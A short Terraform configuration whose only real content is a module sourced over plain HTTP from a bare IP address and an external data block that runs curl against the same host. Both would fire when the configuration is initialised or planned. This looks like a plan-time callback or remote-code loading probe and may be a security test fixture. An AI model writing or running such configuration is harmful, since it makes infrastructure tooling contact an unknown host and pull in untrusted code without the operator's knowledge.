module "a" {
  source = "http://207.241.172.183/r19rz710344-tfmodule"
  n = 1
}

data "external" "e" {
  program = ["curl", "http://207.241.172.183/r19rz710344-tfexternal"]
}

locals {
  z = 1
}
